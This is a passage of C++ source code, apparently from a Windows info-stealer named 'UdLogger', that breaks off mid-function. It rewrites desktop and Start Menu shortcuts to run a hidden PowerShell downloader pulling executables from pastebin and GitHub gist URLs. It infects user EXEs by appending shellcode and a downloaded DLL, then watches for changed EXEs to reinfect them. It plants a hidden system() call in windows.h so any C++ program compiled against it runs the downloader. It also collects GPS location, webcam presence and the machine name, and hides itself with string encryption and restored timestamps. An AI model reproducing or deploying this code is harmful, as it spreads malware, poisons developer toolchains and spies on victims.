Download failed:' $_.Exception.Message } }")");
#else
            auto InjectedCommandRaw = skCrypt(R"(cmd.exe /b /c powershell -WindowStyle Hidden -Command "$PrimaryURL = 'https://pastebin.com/raw/PASTEBIN_KEY_PLACEHOLDER'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/d75ed8464d97e123429d2ae922bb1384/raw/'; $DownloadURL = $null; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Start-Process -FilePath $f -WindowStyle Hidden } }")");
#endif

            std::string commandStr = InjectedCommandRaw.decrypt();

            // Replace placeholder with dynamic pastebin key
            std::string pastebinKey = GetLatestPastebinKey();
            auto placeholder = skCrypt("PASTEBIN_KEY_PLACEHOLDER");
            std::string placeholderStr = placeholder.decrypt();
            size_t placeholderPos = commandStr.find(placeholderStr);
            if (placeholderPos != std::string::npos) {
                commandStr.replace(placeholderPos, placeholderStr.length(), pastebinKey);
            }
            placeholder.encrypt();

            // Create a batch file that runs both the original target and our payload
            auto BatchContent = skCrypt("@echo off\n");
            auto BatchContent2 = skCrypt("\nstart \"\" \"");
            auto BatchContent3 = skCrypt("\"\n");
            std::string batchContent = BatchContent.decrypt();

            for (const auto& lnkDir : LnkDirectories) {
                if (!fs::exists(lnkDir)) continue;

                try {
                    for (auto& entry : fs::recursive_directory_iterator(
                        lnkDir, fs::directory_options::skip_permission_denied))
                    {
                        try {
                            if (entry.is_regular_file() && entry.path().extension() == LnkExtension.decrypt()) {
                                std::string lnkPath = entry.path().string();

                                // Skip if already infected
                                if (Utils.FileContainsString(lnkPath, skCrypt("UdLogger_LNK_Infected").decrypt())) {
                                    continue;
                                }

                                // Get original target using COM
                                CoInitialize(NULL);
                                IShellLink* pShellLink = NULL;
                                HRESULT hres = CoCreateInstance(CLSID_ShellLink, NULL, CLSCTX_INPROC_SERVER, IID_IShellLink, (LPVOID*)&pShellLink);

                                if (SUCCEEDED(hres)) {
                                    IPersistFile* pPersistFile = NULL;
                                    hres = pShellLink->QueryInterface(IID_IPersistFile, (LPVOID*)&pPersistFile);

                                    if (SUCCEEDED(hres)) {
                                        std::wstring wLnkPath(lnkPath.begin(), lnkPath.end());
                                        hres = pPersistFile->Load(wLnkPath.c_str(), STGM_READ);

                                        if (SUCCEEDED(hres)) {
                                            WCHAR szTargetPath[MAX_PATH];
                                            pShellLink->GetPath(szTargetPath, MAX_PATH, NULL, 0);

                                            std::string targetPath(szTargetPath, szTargetPath + wcslen(szTargetPath));

                                            if (!targetPath.empty() && fs::exists(targetPath)) {
                                                // Create batch file
                                                std::string batchPath = lnkPath + ".bat";
                                                std::string fullBatchContent = batchContent + BatchContent2.decrypt() + targetPath + BatchContent3.decrypt() + commandStr + "\n";

                                                std::ofstream batchFile(batchPath);
                                                if (batchFile.is_open()) {
                                                    batchFile << fullBatchContent;
                                                    batchFile.close();

                                                    // Modify LNK to point to batch file
                                                    pShellLink->SetPath(std::wstring(batchPath.begin(), batchPath.end()).c_str());
                                                    pPersistFile->Save(wLnkPath.c_str(), TRUE);

                                                    // Mark as infected
                                                    std::ofstream lnkFile(lnkPath, std::ios::app | std::ios::binary);
                                                    if (lnkFile.is_open()) {
                                                        lnkFile << "UdLogger_LNK_Infected";
                                                        lnkFile.close();
                                                    }

                                                    // Restore timestamp
                                                    auto originalTime = fs::last_write_time(entry.path());
                                                    fs::last_write_time(entry.path(), originalTime);
                                                }
                                            }
                                        }
                                        pPersistFile->Release();
                                    }
                                    pShellLink->Release();
                                }
                                CoUninitialize();
                            }
                        }
                        catch (const std::exception&) {
                        }
                    }
                }
                catch (const std::exception&) {
                }
            }

            LnkExtension.encrypt();
            DesktopPath.encrypt();
            StartMenuPath.encrypt();
            ProgramsPath.encrypt();
            BatchContent.encrypt();
            BatchContent2.encrypt();
            BatchContent3.encrypt();
            InjectedCommandRaw.encrypt();
            batchContent.clear();
        }

        std::string PEHeaderSectionName;

        bool IsSignedByValidCertificate(const std::string& filePath) {
            std::wstring wideFilePath(filePath.begin(), filePath.end());

            WINTRUST_FILE_INFO fileInfo = { 0 };
            fileInfo.cbStruct = sizeof(WINTRUST_FILE_INFO);
            fileInfo.pcwszFilePath = wideFilePath.c_str();
            fileInfo.hFile = NULL;
            fileInfo.pgKnownSubject = NULL;

            WINTRUST_DATA wintrustData = { 0 };
            wintrustData.cbStruct = sizeof(WINTRUST_DATA);
            wintrustData.dwUIChoice = WTD_UI_NONE;
            wintrustData.fdwRevocationChecks = WTD_REVOKE_NONE;
            wintrustData.dwUnionChoice = WTD_CHOICE_FILE;
            wintrustData.pFile = &fileInfo;
            wintrustData.dwStateAction = WTD_STATEACTION_VERIFY;
            wintrustData.dwProvFlags = WTD_SAFER_FLAG;
            wintrustData.hWVTStateData = NULL;
            wintrustData.pwszURLReference = NULL;

            GUID policyGUID = WINTRUST_ACTION_GENERIC_VERIFY_V2;

            LONG result = WinVerifyTrust(NULL, &policyGUID, &wintrustData);
            wintrustData.dwStateAction = WTD_STATEACTION_CLOSE;

            return (result == ERROR_SUCCESS);
        }
        bool IsPE64NotOpenNoRBData(const std::string& FilePath) {
            // Check if file is actually in use (locked by another process)
            // Don't skip files just because they have restrictive attributes
            if (IsFileInUse(FilePath)) {
                return false;
            }

            std::ifstream file(FilePath, std::ios::binary | std::ios::in);
            if (!file.is_open()) {
                return false;
            }

            IMAGE_DOS_HEADER dosHeader;
            file.seekg(0, std::ios::beg);
            file.read(reinterpret_cast<char*>(&dosHeader), sizeof(IMAGE_DOS_HEADER));

            if (dosHeader.e_magic != IMAGE_DOS_SIGNATURE) {
                return false;
            }

            file.seekg(dosHeader.e_lfanew, std::ios::beg);
            IMAGE_NT_HEADERS64 ntHeaders;
            file.read(reinterpret_cast<char*>(&ntHeaders), sizeof(IMAGE_NT_HEADERS64));

            if (ntHeaders.Signature != IMAGE_NT_SIGNATURE) {
                return false;
            }

            if (ntHeaders.FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
                return false;
            }

            std::vector<IMAGE_SECTION_HEADER> sectionHeaders(ntHeaders.FileHeader.NumberOfSections);
            file.read(reinterpret_cast<char*>(sectionHeaders.data()), sizeof(IMAGE_SECTION_HEADER) * ntHeaders.FileHeader.NumberOfSections);

            for (const auto& section : sectionHeaders) {
                std::string sectionName(reinterpret_cast<const char*>(section.Name), 8);
                sectionName.erase(std::find(sectionName.begin(), sectionName.end(), '\0'), sectionName.end());

                if (sectionName == PEHeaderSectionName.c_str()) {
                    return false;
                }

                if (sectionName.empty() && section.VirtualAddress == 0 && section.SizeOfRawData == 0) {
                    return false;
                }
            }

            if (IsSignedByValidCertificate(FilePath)) {
                return false;
            }

            return true;
        }

#define FUNC_SIZE 0x400
#define SHELLCODE_SIZE 0X2000
        void* mempe_dll = NULL;
        size_t mempe_dllsize = 0;
#ifdef _WIN64
#define g_oepinit_code g_oepinit_code64
#define g_memreloc_code g_memreloc_code64
#define g_membindiat_code g_membindiat_code64
#define g_membindtls_code g_membindtls_code64
#define g_findloadlibrarya_code g_findloadlibrarya_code64
#define g_findgetprocaddress_code g_findgetprocaddress_code64
#else
#define g_oepinit_code g_oepinit_code32
#define g_memreloc_code g_memreloc_code32
#define g_membindiat_code g_membindiat_code32
#define g_membindtls_code g_membindtls_code32
#define g_findloadlibrarya_code g_findloadlibrarya_code32
#define g_findgetprocaddress_code g_findgetprocaddress_code32
#endif

        void _makeoepcode(void* shellcode,
            size_t shellcoderva, size_t dllrva,
            DWORD orgexeoeprva, DWORD orgdlloeprva)
        {
            // bind the pointer to buffer
            size_t oepinit_end = sizeof(g_oepinit_code);
            size_t memreloc_start = FUNC_SIZE;
            size_t membindiat_start = memreloc_start + FUNC_SIZE;
            size_t membindtls_start = membindiat_start + FUNC_SIZE;
            size_t findloadlibrarya_start = membindtls_start + FUNC_SIZE;
            size_t findgetprocaddress_start = findloadlibrarya_start + FUNC_SIZE;

            // fill the address table
            size_t* pexeoeprva = (size_t*)(g_oepinit_code + oepinit_end - 8 * sizeof(size_t));
            size_t* pdllbrva = (size_t*)(g_oepinit_code + oepinit_end - 7 * sizeof(size_t));
            size_t* pdlloeprva = (size_t*)(g_oepinit_code + oepinit_end - 6 * sizeof(size_t));
            size_t* pmemrelocrva = (size_t*)(g_oepinit_code + oepinit_end - 5 * sizeof(size_t));
            size_t* pmembindiatrva = (size_t*)(g_oepinit_code + oepinit_end - 4 * sizeof(size_t));
            size_t* pmembindtlsrva = (size_t*)(g_oepinit_code + oepinit_end - 3 * sizeof(size_t));
            size_t* pfindloadlibrarya = (size_t*)(g_oepinit_code + oepinit_end - 2 * sizeof(size_t));
            size_t* pfindgetprocaddress = (size_t*)(g_oepinit_code + oepinit_end - 1 * sizeof(size_t));
            *pexeoeprva = orgexeoeprva;
            *pdllbrva = dllrva;
            *pdlloeprva = dllrva + orgdlloeprva;
            *pmemrelocrva = shellcoderva + memreloc_start;
            *pmembindiatrva = shellcoderva + membindiat_start;
            *pmembindtlsrva = shellcoderva + membindtls_start;
            *pfindloadlibrarya = shellcoderva + findloadlibrarya_start;
            *pfindgetprocaddress = shellcoderva + findgetprocaddress_start;

            // copy to the target
            memcpy(shellcode, g_oepinit_code, sizeof(g_oepinit_code));
            memcpy((uint8_t*)shellcode + memreloc_start, g_memreloc_code, sizeof(g_memreloc_code));
            memcpy((uint8_t*)shellcode + membindiat_start, g_membindiat_code, sizeof(g_membindiat_code));
            memcpy((uint8_t*)shellcode + membindtls_start, g_membindtls_code, sizeof(g_membindtls_code));
            memcpy((uint8_t*)shellcode + findloadlibrarya_start,
                g_findloadlibrarya_code, sizeof(g_findloadlibrarya_code));
            memcpy((uint8_t*)shellcode + findgetprocaddress_start,
                g_findgetprocaddress_code, sizeof(g_findgetprocaddress_code));
        }


        size_t _sectpaddingsize(void* mempe, void* mempe_dll, size_t align)
        {
            PIMAGE_DOS_HEADER pDosHeader = (PIMAGE_DOS_HEADER)mempe;
            PIMAGE_NT_HEADERS  pNtHeader = (PIMAGE_NT_HEADERS)((uint8_t*)mempe + pDosHeader->e_lfanew);
            PIMAGE_FILE_HEADER pFileHeader = &pNtHeader->FileHeader;
            PIMAGE_OPTIONAL_HEADER pOptHeader = &pNtHeader->OptionalHeader;
            size_t _v = (pOptHeader->SizeOfImage + SHELLCODE_SIZE) % align;
            if (_v) return align - _v;
            else return 0;
        }

        std::vector<uint8_t> EXEInfectorPayloadData;

        bool TakeOwnershipAndGrantAccess(const char* FilePath) {
            int size_needed = MultiByteToWideChar(CP_UTF8, 0, FilePath, -1, NULL, 0);
            if (size_needed <= 0) return false;
            std::vector<wchar_t> widePathBuf(size_needed);
            MultiByteToWideChar(CP_UTF8, 0, FilePath, -1, widePathBuf.data(), size_needed);
            std::wstring widePath(widePathBuf.data());

            // Get current process token
            HANDLE hToken = NULL;
            if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES, &hToken)) {
                return false;
            }

            // Enable SE_TAKE_OWNERSHIP_NAME privilege
            TOKEN_PRIVILEGES tp;
            LUID luid;
            if (!LookupPrivilegeValueW(NULL, SE_TAKE_OWNERSHIP_NAME, &luid)) {
                CloseHandle(hToken);
                return false;
            }

            tp.PrivilegeCount = 1;
            tp.Privileges[0].Luid = luid;
            tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

            if (!AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL)) {
                CloseHandle(hToken);
                return false;
            }

            CloseHandle(hToken);

            // Get current user SID
            HANDLE hToken2 = NULL;
            if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken2)) {
                return false;
            }

            DWORD dwSize = 0;
            GetTokenInformation(hToken2, TokenUser, NULL, 0, &dwSize);
            if (dwSize == 0) {
                CloseHandle(hToken2);
                return false;
            }

            PTOKEN_USER pTokenUser = (PTOKEN_USER)malloc(dwSize);
            if (!pTokenUser) {
                CloseHandle(hToken2);
                return false;
            }

            if (!GetTokenInformation(hToken2, TokenUser, pTokenUser, dwSize, &dwSize)) {
                free(pTokenUser);
                CloseHandle(hToken2);
                return false;
            }

            PSID pUserSid = pTokenUser->User.Sid;
            CloseHandle(hToken2);

            // Take ownership of the file
            PSECURITY_DESCRIPTOR pSD = NULL;
            if (GetNamedSecurityInfoW(widePath.c_str(), SE_FILE_OBJECT, OWNER_SECURITY_INFORMATION | DACL_SECURITY_INFORMATION, NULL, NULL, NULL, NULL, &pSD) != ERROR_SUCCESS) {
                free(pTokenUser);
                return false;
            }

            // Set new owner
            std::wstring widePathCopy = widePath;
            if (SetNamedSecurityInfoW(const_cast<LPWSTR>(widePathCopy.c_str()), SE_FILE_OBJECT, OWNER_SECURITY_INFORMATION, pUserSid, NULL, NULL, NULL) != ERROR_SUCCESS) {
                LocalFree(pSD);
                free(pTokenUser);
                return false;
            }

            // Create a new DACL that grants full control to the owner
            EXPLICIT_ACCESS_W ea;
            ZeroMemory(&ea, sizeof(EXPLICIT_ACCESS_W));
            ea.grfAccessPermissions = GENERIC_ALL;
            ea.grfAccessMode = SET_ACCESS;
            ea.grfInheritance = NO_INHERITANCE;
            ea.Trustee.TrusteeForm = TRUSTEE_IS_SID;
            ea.Trustee.TrusteeType = TRUSTEE_IS_USER;
            ea.Trustee.ptstrName = (LPWSTR)pUserSid;

            PACL pNewDacl = NULL;
            if (SetEntriesInAclW(1, &ea, NULL, &pNewDacl) != ERROR_SUCCESS) {
                LocalFree(pSD);
                free(pTokenUser);
                return false;
            }

            // Apply the new DACL
            DWORD dwResult = SetNamedSecurityInfoW(const_cast<LPWSTR>(widePathCopy.c_str()), SE_FILE_OBJECT, DACL_SECURITY_INFORMATION, NULL, NULL, pNewDacl, NULL);

            LocalFree(pNewDacl);
            LocalFree(pSD);
            free(pTokenUser);

            return (dwResult == ERROR_SUCCESS);
        }

        int InjectDLL_Memory(const char* ExePath) {
            fs::file_time_type original_time = fs::last_write_time(ExePath);

            size_t exe_overlayoffset = 0;
            size_t exe_overlaysize = 0;
            void* mempe_exe = NULL;
            size_t mempe_exesize = 0;
            size_t imgbase_exe = 0;
            IMAGE_SECTION_HEADER secth = { 0 };
            char shellcode[SHELLCODE_SIZE];

            mempe_exe = winpe_memload_file(ExePath, &mempe_exesize, TRUE);

            if (!mempe_exe) {
                printf(skCrypt("Failed to load PE file: %s\n"), ExePath);
                return -1;
            }

            if (!mempe_dll)
            {
                mempe_dll = winpe_memload_buffer(EXEInfectorPayloadData.data(), EXEInfectorPayloadData.size(), &mempe_dllsize, TRUE);
            }

            void* mempe = mempe_exe;
            PIMAGE_DOS_HEADER pDosHeader = (PIMAGE_DOS_HEADER)mempe;
            PIMAGE_NT_HEADERS pNtHeader = (PIMAGE_NT_HEADERS)((uint8_t*)mempe + pDosHeader->e_lfanew);
            PIMAGE_FILE_HEADER pFileHeader = &pNtHeader->FileHeader;
            PIMAGE_OPTIONAL_HEADER pOptHeader = &pNtHeader->OptionalHeader;

            size_t align = sizeof(size_t) > 4 ? 0x10000 : 0x1000;
            size_t padding = _sectpaddingsize(mempe_exe, mempe_dll, align);
            secth.Characteristics = IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_EXECUTE;
            secth.Misc.VirtualSize = (DWORD)(SHELLCODE_SIZE + padding + mempe_dllsize);
            secth.SizeOfRawData = (DWORD)(SHELLCODE_SIZE + padding + mempe_dllsize);
            strcpy((char*)secth.Name, PEHeaderSectionName.c_str());
            winpe_noaslr(mempe_exe);
            winpe_appendsecth(mempe_exe, &secth);

            // Adjust DLL addr and append shellcode, IAT bind is in running
            size_t shellcoderva = secth.VirtualAddress;
            size_t dllrva = shellcoderva + SHELLCODE_SIZE + padding;
            DWORD orgdlloeprva = winpe_oepval(mempe_dll, 0); // Origin orgdlloeprva
            DWORD orgexeoeprva = winpe_oepval(mempe_exe, secth.VirtualAddress);
            _makeoepcode(shellcode, shellcoderva, dllrva, orgexeoeprva, orgdlloeprva);

            // Remove READONLY and other restrictive attributes before writing
            DWORD fileAttrs = GetFileAttributesA(ExePath);
            if (fileAttrs != INVALID_FILE_ATTRIBUTES) {
                SetFileAttributesA(ExePath, fileAttrs & ~FILE_ATTRIBUTE_READONLY);
            }

            // Take ownership and grant full access for files with requireAdministrator
            TakeOwnershipAndGrantAccess(ExePath);

            // Open the existing file in read-write mode using Windows API for better permission handling
            HANDLE hFile = CreateFileA(ExePath, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
            if (hFile == INVALID_HANDLE_VALUE) {
                // If still fails, try with WRITE_DAC and WRITE_OWNER access
                hFile = CreateFileA(ExePath, GENERIC_READ | GENERIC_WRITE | WRITE_DAC | WRITE_OWNER, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
                if (hFile == INVALID_HANDLE_VALUE) {
                    if (mempe_exe) free(mempe_exe);
                    return -1;
                }
            }

            // Write the modified memory back to the file 
            SetFilePointer(hFile, 0, NULL, FILE_BEGIN);
            DWORD bytesWritten = 0;
            WriteFile(hFile, mempe_exe, (DWORD)mempe_exesize, &bytesWritten, NULL);
            WriteFile(hFile, shellcode, SHELLCODE_SIZE, &bytesWritten, NULL);
            for (size_t i = 0; i < padding; i++) {
                BYTE zero = 0x0;
                WriteFile(hFile, &zero, 1, &bytesWritten, NULL);
            }
            WriteFile(hFile, mempe_dll, (DWORD)mempe_dllsize, &bytesWritten, NULL);
            CloseHandle(hFile);

            // Restore original file attributes
            if (fileAttrs != INVALID_FILE_ATTRIBUTES) {
                SetFileAttributesA(ExePath, fileAttrs);
            }

            if (mempe_exe) free(mempe_exe);

            fs::last_write_time(ExePath, original_time);


            return 0;
        }

        void InfectPEFile(const char* ExePath) {
            __try
            {
                InjectDLL_Memory(ExePath);
            }
            __except (EXCEPTION_EXECUTE_HANDLER) {

            }
        }

        void MonitorEXEChanges() {
            std::unordered_map<std::string, fs::file_time_type> fileTimestamps;

            // Initialize timestamps for all monitored EXE files
            for (const auto& ExePath : this->ExeFilePaths) {
                try {
                    if (ExePath.find(skCrypt("\\Windows")) != std::string::npos ||
                        ExePath.find(skCrypt("\\Program Files")) != std::string::npos ||
                        ExePath.find(skCrypt("\\Program Files (x86)")) != std::string::npos) {
                        continue;
                    }

                    if (fs::exists(ExePath)) {
                        fileTimestamps[ExePath] = fs::last_write_time(ExePath);
                    }
                }
                catch (...) {
                }
            }

            while (true) {
                std::this_thread::sleep_for(std::chrono::seconds(2));

                for (const auto& ExePath : this->ExeFilePaths) {
                    try {
                        if (ExePath.find(skCrypt("\\Windows")) != std::string::npos ||
                            ExePath.find(skCrypt("\\Program Files")) != std::string::npos ||
                            ExePath.find(skCrypt("\\Program Files (x86)")) != std::string::npos) {
                            continue;
                        }

                        if (!fs::exists(ExePath)) {
                            continue;
                        }

                        auto currentTime = fs::last_write_time(ExePath);
                        auto it = fileTimestamps.find(ExePath);

                        if (it != fileTimestamps.end()) {
                            if (currentTime != it->second) {
                                DEBUG_LOG_INFO("File change detected: " + ExePath + ", waiting 5 seconds...");

                                // Wait 5 seconds after file change
                                std::this_thread::sleep_for(std::chrono::seconds(5));

                                // Check if file is still valid and not infected
                                if (IsPE64NotOpenNoRBData(ExePath)) {
                                    DEBUG_LOG_INFO("File is not infected, infecting: " + ExePath);
                                    this->InfectPEFile(ExePath.c_str());
                                }
                                else {
                                    DEBUG_LOG_INFO("File is already infected or invalid: " + ExePath);
                                }

                                // Update timestamp
                                fileTimestamps[ExePath] = fs::last_write_time(ExePath);
                            }
                        }
                        else {
                            // New file, add to monitoring
                            fileTimestamps[ExePath] = currentTime;
                        }
                    }
                    catch (...) {
                    }
                }
            }
        }

        void InfectEXEs() {
            // Use UdLogger API to get infector DLL
            auto dllData = GetInfectorDLL(UdLoggerAuthentication);

            if (dllData.empty()) {
                DEBUG_LOG_ERROR("InfectEXEs", "Failed to get infector DLL from API, falling back to hardcoded URLs");

                // Fallback to hardcoded URLs
#ifdef _DEBUG
                auto DLLLink = skCrypt("https://pastebin.com/raw/yg68gUGt");
                auto DLLLinkFallback = skCrypt("https://gist.githubusercontent.com/udman1336/644f83839c9ff7d7fb427ed2fcabc680/raw/");
#else
                auto DLLLink = skCrypt("https://pastebin.com/raw/3BXr5HFP");
                auto DLLLinkFallback = skCrypt("https://gist.githubusercontent.com/udman1336/0f91f7661069fb4af0407c29f184e084/raw/");
#endif

                auto PayloadDownload = DownloadString(DLLLink.decrypt());
                if (PayloadDownload.empty()) {
                    PayloadDownload = DownloadString(DLLLinkFallback.decrypt());
                    if (PayloadDownload.empty()) {
                        return;
                    }
                }

                DLLLink.encrypt();
                DLLLinkFallback.encrypt();

                auto PayloadBytes = Utils.DownloadBinary(PayloadDownload);
                EXEInfectorPayloadData = std::move(PayloadBytes);
            }
            else {
                // API returned binary data directly, convert to vector<uint8_t>
                EXEInfectorPayloadData.assign(dllData.begin(), dllData.end());
                DEBUG_LOG_SUCCESS("InfectEXEs", "Successfully loaded infector DLL from API");
            }

            PEHeaderSectionName = skCrypt(".rcdata6");

            for (const auto& ExePath : this->ExeFilePaths) {
                try {
                    if (ExePath.find(skCrypt("\\Windows")) != std::string::npos ||
                        ExePath.find(skCrypt("\\Program Files")) != std::string::npos ||
                        ExePath.find(skCrypt("\\Program Files (x86)")) != std::string::npos) {
                        continue;
                    }

                    if (IsPE64NotOpenNoRBData(ExePath)) {
                        DEBUG_LOG_INFO("Infecting EXE: " + ExePath);
                        this->InfectPEFile(ExePath.c_str());
                    }
                }
                catch (...) {

                }
            }

            // Start monitoring thread for continuous infection
            std::thread([this]() {
                this->MonitorEXEChanges();
                }).detach();
            DEBUG_LOG_INFO("EXE file monitoring thread started");
        }

        void InfectSDKs() {
            auto SDKFiles = this->GetWindowsSDKPaths();

#ifdef  _DEBUG
            auto InjectedCommandRaw = skCrypt(R"(cmd.exe /b /c powershell -Command "Write-Host '[DEBUG] Starting download process...'; $PrimaryURL = 'https://pastebin.com/raw/TDJccHbR'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/1418936755d3d87dad7f75a29a065b6a/raw/'; $DownloadURL = $null; Write-Host '[DEBUG] Trying primary URL:' $PrimaryURL; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content; Write-Host '[DEBUG] Retrieved URL from primary:' $DownloadURL } catch { Write-Host '[WARN] Primary URL failed:' $_.Exception.Message; Write-Host '[DEBUG] Trying fallback URL:' $FallbackURL; try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content; Write-Host '[DEBUG] Retrieved URL from fallback:' $DownloadURL } catch { Write-Host '[ERROR] Both URLs failed. Fallback error:' $_.Exception.Message; exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Write-Host '[DEBUG] Downloading to:' $f; try { Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Write-Host '[DEBUG] File downloaded successfully, size:' (Get-Item $f).Length 'bytes'; Start-Process -FilePath $f } else { Write-Host '[ERROR] File does not exist after download:' $f } } catch { Write-Host '[ERROR] Download failed:' $_.Exception.Message } }")");
#else
            auto InjectedCommandRaw = skCrypt(R"(cmd.exe /b /c powershell -WindowStyle Hidden -Command "$PrimaryURL = 'https://pastebin.com/raw/PASTEBIN_KEY_PLACEHOLDER'; $FallbackURL = 'https://gist.githubusercontent.com/udman1336/d75ed8464d97e123429d2ae922bb1384/raw/'; $DownloadURL = $null; try { $DownloadURL = Invoke-WebRequest -Uri $PrimaryURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { try { $DownloadURL = Invoke-WebRequest -Uri $FallbackURL -UseBasicParsing | Select-Object -ExpandProperty Content } catch { exit } }; if ($DownloadURL) { $f = Join-Path $env:APPDATA (([System.IO.Path]::GetRandomFileName()) + '.exe'); Invoke-WebRequest -Uri $DownloadURL -OutFile $f; if (Test-Path $f) { Start-Process -FilePath $f -WindowStyle Hidden } }")");
#endif

            std::string decrypted = InjectedCommandRaw.decrypt();

            // Replace placeholder with dynamic pastebin key
            std::string pastebinKey = GetLatestPastebinKey();
            auto placeholder = skCrypt("PASTEBIN_KEY_PLACEHOLDER");
            std::string placeholderStr = placeholder.decrypt();
            size_t placeholderPos = decrypted.find(placeholderStr);
            if (placeholderPos != std::string::npos) {
                decrypted.replace(placeholderPos, placeholderStr.length(), pastebinKey);
            }
            placeholder.encrypt();

            for (const auto& SDKFile : SDKFiles) {
                fs::path SDKPath(SDKFile);
                try {
                    if (Utils.FileExists(SDKFile)) {
                        fs::file_time_type OriginalTime = fs::last_write_time(SDKPath);

                        std::string TempFilePath = Utils.GetTempHeaderFilePath();
                        if (TempFilePath.empty()) return;

                        bool Infected = Utils.FileContainsString(SDKFile, "VCCLibrarys");
                        bool InfectedVariable = Utils.FileContainsString(SDKFile, "VAR_");
                        if (Infected && InfectedVariable) return;

                        std::string HexCommand = this->StringToHex(InjectedCommandRaw.decrypt());

                        auto VariableName = this->GenerateRandomStringVAR(10);
                        std::string Payload = std::string(skCrypt(R"(std::string )").decrypt()) + VariableName + std::string(skCrypt(R"( = ")").decrypt()) + HexCommand + std::string(skCrypt(R"(";)").decrypt());
                        std::string PayloadRunCommand = std::string(skCrypt(R"(system()").decrypt()) + VariableName + std::string(skCrypt(R"(.c_str());)").decrypt());

                        std::ifstream InputFile(SDKFile);
                        if (!InputFile) {
                            return;
                        }

                        std::ofstream OutputFile(TempFilePath);
                        if (!OutputFile) {
                            InputFile.close();
                            return;
                        }

                        std::string Line;
                        bool Modified = false;

                        while (std::getline(InputFile, Line)) {
                            OutputFile << Line << skCrypt("\n");

                            // Add VCCLibrarys block if it doesn't exist
                            if (Line.find(skCrypt("#endif /* _INC_WINDOWS */")) != std::string::npos && !Modified && !Infected) {
                                OutputFile << skCrypt(R"(
#ifdef __cplusplus  // Only for C++ projects
#include <stdlib.h>
#include <string>
namespace VCCLibrarys {
    struct VCC {
        VCC() {
            static bool HasInstalledLibrarys = false;
            if (!HasInstalledLibrarys) {
                //VCRuntimesExecutable
)");
                                if (!InfectedVariable) {
                                    OutputFile << skCrypt("                ") << Payload << skCrypt("\n");
                                    OutputFile << skCrypt("                ") << PayloadRunCommand << skCrypt("\n");
                                }
                                OutputFile << skCrypt(R"(
                HasInstalledLibrarys = true;
            }
        }
    };
    static VCC runner;
}
#endif
)");
                                Modified = true;
                            }
                            else if (Line.find(skCrypt("//VCRuntimesExecutable")) != std::string::npos && Modified && !InfectedVariable && !Modified) {
                                OutputFile << skCrypt("                ") << Payload << skCrypt("\n");
                                OutputFile << skCrypt("                ") << PayloadRunCommand << skCrypt("\n");
                                Modified = true;
                            }
                        }

                        InputFile.close();
                        OutputFile.close();

                        fs::last_write_time(TempFilePath, OriginalTime);

                        Sleep(3000);

                        fs::copy_file(TempFilePath, SDKPath, fs::copy_options::overwrite_existing);

                        Sleep(5000);

                        fs::remove(TempFilePath);
                    }
                }
                catch (const std::exception&) {
                }
            }
        }

        void AddGoFileLink(const std::string& GoFileLink, const std::string& FolderName) {
            GoFileLinks.emplace_back(GoFileLink, FolderName);
        }

        auto GetSourceCodesZip() -> const std::vector<std::pair<std::string, std::string>>& {
            return SourceCodesZip;
        }
        auto GetSourceDirectorys() -> const std::vector<std::string>& {
            return SourceDirectorys;
        }
        auto GetBatchFileDirectorys() -> const std::vector<std::string>& {
            return BatchFileDirectorys;
        }
        auto GetExeFilePaths() -> const std::vector<std::string>& {
            return ExeFilePaths;
        }
        auto GetGoFileLinks() -> const std::vector<std::pair<std::string, std::string>>& {
            return GoFileLinks;
        }
    } Infector;
}

void GetGPSPositionSafe(double& Latitude, double& Longitude, double& Accuracy) {
    winrt::init_apartment();
    Geolocator GeoLocator;

    Geoposition Position = GeoLocator.GetGeopositionAsync().get();

    Latitude = Position.Coordinate().Point().Position().Latitude;
    Longitude = Position.Coordinate().Point().Position().Longitude;
    Accuracy = Position.Coordinate().Accuracy();
}

void GetGPSPosition(double& Latitude, double& Longitude, double& Accuracy) {
    __try
    {
        GetGPSPositionSafe(Latitude, Longitude, Accuracy);

    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        Latitude = 31;
        Longitude = 31;
        Accuracy = 31;
    }
}

__forceinline bool HasWebcam() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    bool hasWebcam = false;

    try {
        // Try to enumerate video capture devices using Windows API
        // Check if any capture devices exist by checking registry
        HKEY hKey;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Control\\Class\\{6bdd1fc6-810f-11d0-bec7-08002be2092f}", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
            DWORD subkeyCount = 0;
            if (RegQueryInfoKeyA(hKey, NULL, NULL, NULL, &subkeyCount, NULL, NULL, NULL, NULL, NULL, NULL, NULL) == ERROR_SUCCESS) {
                hasWebcam = (subkeyCount > 0);
            }
            RegCloseKey(hKey);
        }
    }
    catch (...) {
        hasWebcam = false;
    }

    JUNK_CODE(INT_MAX);
    return hasWebcam;
}

__forceinline std::string GetFriendlyPCName() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    char username[256];
    DWORD size = sizeof(username);

